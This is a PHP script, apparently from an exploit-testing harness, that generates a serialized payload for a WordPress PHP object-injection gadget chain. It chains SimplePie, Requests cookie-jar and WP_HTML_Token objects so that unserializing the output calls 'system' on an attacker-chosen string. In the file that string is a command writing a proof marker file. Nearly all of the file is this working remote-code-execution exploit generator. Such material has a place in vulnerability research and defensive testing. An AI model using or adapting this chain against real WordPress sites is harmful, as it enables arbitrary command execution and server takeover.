<?php
/**
 * PHP deserialization-chain payload generator
 * project: wordpress  chain: rce-nestjar
 * chain: set -eu cd "$(dirname "$0")/../.." exec sh exh/bin/run_case.sh rce-nestjar
 *
 * Complete PHP source: stub classes + __props property-name order table rebuild the object graph;
 * hunt_ws() serializes with manifest semantics (enums not deduped, object handles deduped as r:n); output is byte-identical to the manifest payload.
 * usage: php gen_rce-nestjar.php > payload.ser
 */

namespace SimplePie {
#[\AllowDynamicProperties]
class SimplePie {
    public $data;
    public $error;
    public $status_code;
    public $sanitize;
    public $useragent;
    public $feed_url;
    public $permanent_url;
    public $file;
    public $raw_data;
    public $timeout;
    public $curl_options;
    public $force_fsockopen;
    public $force_feed;
    public $enable_cache;
    public $cache;
    public $cache_namefilter;
    public $force_cache_fallback;
    public $cache_duration;
    public $autodiscovery_cache_duration;
    public $cache_location;
    public $cache_name_function;
    public $order_by_date;
    public $input_encoding;
    public $autodiscovery;
    public $registry;
    public $max_checked_feeds;
    public $all_discovered_feeds;
    public $image_handler;
    public $multifeed_url;
    public $multifeed_objects;
    public $config_settings;
    public $item_limit;
    public $check_modified;
    public $strip_attributes;
    public $add_attributes;
    public $strip_htmltags;
    public $rename_attributes;
    public $enable_exceptions;
    public $http_client;
    public $http_client_injected;
}
}

namespace WpOrg\Requests\Cookie {
#[\AllowDynamicProperties]
class Jar {
    public $cookies;
}
}

namespace {
#[\AllowDynamicProperties]
class WP_HTML_Token {
    public $bookmark_name;
    public $node_name;
    public $has_self_closing_flag;
    public $namespace;
    public $integration_node_type;
    public $on_destroy;
}
}

namespace {
define('HUNT_ENUM_DEDUP', false); // this chain: enums not deduped (repeated E:)
// no enums/internal-class objects in this chain; generation is fully standalone (framework not needed)

\ini_set('display_errors', 'stderr'); // errors to stderr; stdout carries only the payload

function setp($o, string $prop, $v): void {
    // 1) reflection write (works for internal classes / private props)
    foreach ([$o, "getParent"] as $_) {}
    try {
        $rp = new ReflectionProperty($o, $prop);
        $rp->setAccessible(true);
        $rp->setValue($o, $v);
        return;
    } catch (\Throwable $e) { }
    // 2) scoped closure (dynamic props)
    for ($c = new ReflectionClass($o); $c; $c = $c->getParentClass()) {
        try {
            Closure::bind(function () use ($o, $prop, $v) { $o->{$prop} = $v; }, $o, $c->getName())->__invoke();
            return;
        } catch (\Throwable $e) { }
    }
    // 3) direct assignment (when the internal class allows dynamic props)
    try { $o->{$prop} = $v; return; } catch (\Throwable $e) { }
    throw new RuntimeException("setp failed: " . get_class($o) . "::$prop");
}
class SOBJ { public $cn; public $props; public function __construct(string $c, array $p) { $this->cn = $c; $this->props = $p; } }
class DT { public $frag; public function __construct(string $f) { $this->frag = $f; } }
class EH { public $enum; public function __construct($e) { $this->enum = $e; } }
function enum_of($e) { return new EH($e); }
function hunt_ws($v, ?array &$seen = null, int &$n = 1): string {
    // manifest-semantics serialization: every value counted; enums emit full E: (not deduped); objects deduped by handle (second time r:n);
    // arrays always fully output; object properties follow the __props table (mangled names emitted as-is).
    if ($seen === null) $seen = [];
    $n++;
    if ($v === null) return 'N;';
    if (is_bool($v)) return $v ? 'b:1;' : 'b:0;';
    if (is_int($v)) return 'i:' . $v . ';';
    if (is_float($v) || is_string($v)) return serialize($v);
    if ($v instanceof DT) {
        $dk = 'dt:' . spl_object_id($v);
        if (isset($seen[$dk])) return 'r:' . $seen[$dk] . ';';
        $seen[$dk] = $n - 1;
        return $v->frag;
    }
    if ($v instanceof SOBJ) {
        // real-class wrapper: emit original manifest keys/values (unserialize maps them back onto real class props)
        $key = 'sobj:' . spl_object_id($v);
        if (isset($seen[$key])) return 'r:' . $seen[$key] . ';';
        $seen[$key] = $n - 1;
        $out = 'O:' . strlen($v->cn) . ':"' . $v->cn . '":' . count($v->props) . ':{';
        foreach ($v->props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    if ($v instanceof EH) {
        // enum wrapper: each payload node gets its own wrapper => full E:; r: refs share one wrapper => r:n
        $ek = 'eh:' . spl_object_id($v);
        if (isset($seen[$ek])) return 'r:' . $seen[$ek] . ';';
        $seen[$ek] = $n - 1;
        return serialize($v->enum);
    }
    if ($v instanceof \UnitEnum) return serialize($v);
    if (is_array($v)) {
        $out = 'a:' . count($v) . ':{';
        foreach ($v as $k => $val) $out .= serialize($k) . hunt_ws($val, $seen, $n);
        return $out . '}';
    }
    if (is_object($v)) {
        $key = spl_object_id($v);
        if (isset($seen[$key])) { return 'r:' . $seen[$key] . ';'; } // an r: occurrence itself takes a slot (already +1 on entry)
        $seen[$key] = $n - 1;
        if ($v instanceof \Serializable && !$v instanceof \UnitEnum) {
            $cn = get_class($v);
            if (!method_exists($cn, '__serialize')) {
                $data = $v->serialize();
                return 'C:' . strlen($cn) . ':"' . $cn . '":' . strlen($data) . ':{' . $data . '}';
            }
        }
        $cn = get_class($v);
        if (method_exists($cn, '__serialize') && !property_exists($v, '__props')) {
            // real-class __serialize: delegate to PHP native handling (incl. refs/enums)
            return serialize($v);
        }
        if (property_exists($v, '__props') && is_array($v->__props)) {
            $names = $v->__props;
            $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($names) . ':{';
            foreach ($names as $raw) {
                $sn = is_int($raw) ? 'p' . $raw : preg_replace('/[^A-Za-z0-9_]/', '_', preg_replace('/^\x00[^\x00]*\x00|^\x00\*\x00/', '', $raw));
                $val = $v->{$sn} ?? null;
                $out .= serialize($raw) . hunt_ws($val, $seen, $n);
            }
            return $out . '}';
        }
        $props = (array) $v;
        $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($props) . ':{';
        foreach ($props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    throw new RuntimeException('hunt_ws: unsupported type');
}

// ---------- object graph construction ----------
$v1 = (new \ReflectionClass('SimplePie\\SimplePie'))->newInstanceWithoutConstructor();
$v1->__props = ["data", "error", "status_code", "sanitize", "useragent", "feed_url", "permanent_url", "\x00SimplePie\\SimplePie\x00file", "raw_data", "timeout", "curl_options", "force_fsockopen", "force_feed", "\x00SimplePie\\SimplePie\x00enable_cache", "\x00SimplePie\\SimplePie\x00cache", "\x00SimplePie\\SimplePie\x00cache_namefilter", "force_cache_fallback", "cache_duration", "autodiscovery_cache_duration", "cache_location", "cache_name_function", "order_by_date", "input_encoding", "autodiscovery", "registry", "max_checked_feeds", "all_discovered_feeds", "image_handler", "multifeed_url", "multifeed_objects", "config_settings", "item_limit", "check_modified", "strip_attributes", "add_attributes", "strip_htmltags", "rename_attributes", "enable_exceptions", "\x00SimplePie\\SimplePie\x00http_client", "\x00SimplePie\\SimplePie\x00http_client_injected"];
$v4 = (new \ReflectionClass('SimplePie\\SimplePie'))->newInstanceWithoutConstructor();
$v4->__props = ["data", "error", "status_code", "sanitize", "useragent", "feed_url", "permanent_url", "\x00SimplePie\\SimplePie\x00file", "raw_data", "timeout", "curl_options", "force_fsockopen", "force_feed", "\x00SimplePie\\SimplePie\x00enable_cache", "\x00SimplePie\\SimplePie\x00cache", "\x00SimplePie\\SimplePie\x00cache_namefilter", "force_cache_fallback", "cache_duration", "autodiscovery_cache_duration", "cache_location", "cache_name_function", "order_by_date", "input_encoding", "autodiscovery", "registry", "max_checked_feeds", "all_discovered_feeds", "image_handler", "multifeed_url", "multifeed_objects", "config_settings", "item_limit", "check_modified", "strip_attributes", "add_attributes", "strip_htmltags", "rename_attributes", "enable_exceptions", "\x00SimplePie\\SimplePie\x00http_client", "\x00SimplePie\\SimplePie\x00http_client_injected"];
$v5 = (new \ReflectionClass('WpOrg\\Requests\\Cookie\\Jar'))->newInstanceWithoutConstructor();
$v5->__props = ["\x00*\x00cookies"];
$v8 = (new \ReflectionClass('WP_HTML_Token'))->newInstanceWithoutConstructor();
$v8->__props = ["bookmark_name", "node_name", "has_self_closing_flag", "namespace", "integration_node_type", "on_destroy"];
setp($v8, "bookmark_name", "printf HUNT_RCE_rce-nestjar > exh/proof/rce-nestjar.txt");
setp($v8, "node_name", null);
setp($v8, "has_self_closing_flag", false);
setp($v8, "namespace", "html");
setp($v8, "integration_node_type", null);
setp($v8, "on_destroy", "system");
setp($v5, "cookies", ["items" => [0 => $v8]]);
setp($v4, "data", $v5);
setp($v4, "error", null);
setp($v4, "status_code", 0);
setp($v4, "sanitize", null);
setp($v4, "useragent", "");
setp($v4, "feed_url", null);
setp($v4, "permanent_url", null);
setp($v4, "file", null);
setp($v4, "raw_data", null);
setp($v4, "timeout", 10);
setp($v4, "curl_options", []);
setp($v4, "force_fsockopen", false);
setp($v4, "force_feed", false);
setp($v4, "enable_cache", true);
setp($v4, "cache", null);
setp($v4, "cache_namefilter", null);
setp($v4, "force_cache_fallback", false);
setp($v4, "cache_duration", 3600);
setp($v4, "autodiscovery_cache_duration", 604800);
setp($v4, "cache_location", "./cache");
setp($v4, "cache_name_function", "md5");
setp($v4, "order_by_date", true);
setp($v4, "input_encoding", false);
setp($v4, "autodiscovery", 31);
setp($v4, "registry", null);
setp($v4, "max_checked_feeds", 10);
setp($v4, "all_discovered_feeds", []);
setp($v4, "image_handler", "");
setp($v4, "multifeed_url", []);
setp($v4, "multifeed_objects", []);
setp($v4, "config_settings", null);
setp($v4, "item_limit", 0);
setp($v4, "check_modified", false);
setp($v4, "strip_attributes", [0 => "bgsound", 1 => "class", 2 => "expr", 3 => "id", 4 => "style", 5 => "onclick", 6 => "onerror", 7 => "onfinish", 8 => "onmouseover", 9 => "onmouseout", 10 => "onfocus", 11 => "onblur", 12 => "lowsrc", 13 => "dynsrc"]);
setp($v4, "add_attributes", ["audio" => ["preload" => "none"], "iframe" => ["sandbox" => "allow-scripts allow-same-origin"], "video" => ["preload" => "none"]]);
setp($v4, "strip_htmltags", [0 => "base", 1 => "blink", 2 => "body", 3 => "doctype", 4 => "embed", 5 => "font", 6 => "form", 7 => "frame", 8 => "frameset", 9 => "html", 10 => "iframe", 11 => "input", 12 => "marquee", 13 => "meta", 14 => "noscript", 15 => "object", 16 => "param", 17 => "script", 18 => "style"]);
setp($v4, "rename_attributes", []);
setp($v4, "enable_exceptions", false);
setp($v4, "http_client", null);
setp($v4, "http_client_injected", false);
setp($v1, "data", ["items" => [0 => $v4]]);
setp($v1, "error", null);
setp($v1, "status_code", 0);
setp($v1, "sanitize", null);
setp($v1, "useragent", "");
setp($v1, "feed_url", null);
setp($v1, "permanent_url", null);
setp($v1, "file", null);
setp($v1, "raw_data", null);
setp($v1, "timeout", 10);
setp($v1, "curl_options", []);
setp($v1, "force_fsockopen", false);
setp($v1, "force_feed", false);
setp($v1, "enable_cache", true);
setp($v1, "cache", null);
setp($v1, "cache_namefilter", null);
setp($v1, "force_cache_fallback", false);
setp($v1, "cache_duration", 3600);
setp($v1, "autodiscovery_cache_duration", 604800);
setp($v1, "cache_location", "./cache");
setp($v1, "cache_name_function", "md5");
setp($v1, "order_by_date", true);
setp($v1, "input_encoding", false);
setp($v1, "autodiscovery", 31);
setp($v1, "registry", null);
setp($v1, "max_checked_feeds", 10);
setp($v1, "all_discovered_feeds", []);
setp($v1, "image_handler", "");
setp($v1, "multifeed_url", []);
setp($v1, "multifeed_objects", []);
setp($v1, "config_settings", null);
setp($v1, "item_limit", 0);
setp($v1, "check_modified", false);
setp($v1, "strip_attributes", [0 => "bgsound", 1 => "class", 2 => "expr", 3 => "id", 4 => "style", 5 => "onclick", 6 => "onerror", 7 => "onfinish", 8 => "onmouseover", 9 => "onmouseout", 10 => "onfocus", 11 => "onblur", 12 => "lowsrc", 13 => "dynsrc"]);
setp($v1, "add_attributes", ["audio" => ["preload" => "none"], "iframe" => ["sandbox" => "allow-scripts allow-same-origin"], "video" => ["preload" => "none"]]);
setp($v1, "strip_htmltags", [0 => "base", 1 => "blink", 2 => "body", 3 => "doctype", 4 => "embed", 5 => "font", 6 => "form", 7 => "frame", 8 => "frameset", 9 => "html", 10 => "iframe", 11 => "input", 12 => "marquee", 13 => "meta", 14 => "noscript", 15 => "object", 16 => "param", 17 => "script", 18 => "style"]);
setp($v1, "rename_attributes", []);
setp($v1, "enable_exceptions", false);
setp($v1, "http_client", null);
setp($v1, "http_client_injected", false);

echo hunt_ws($v1);
}
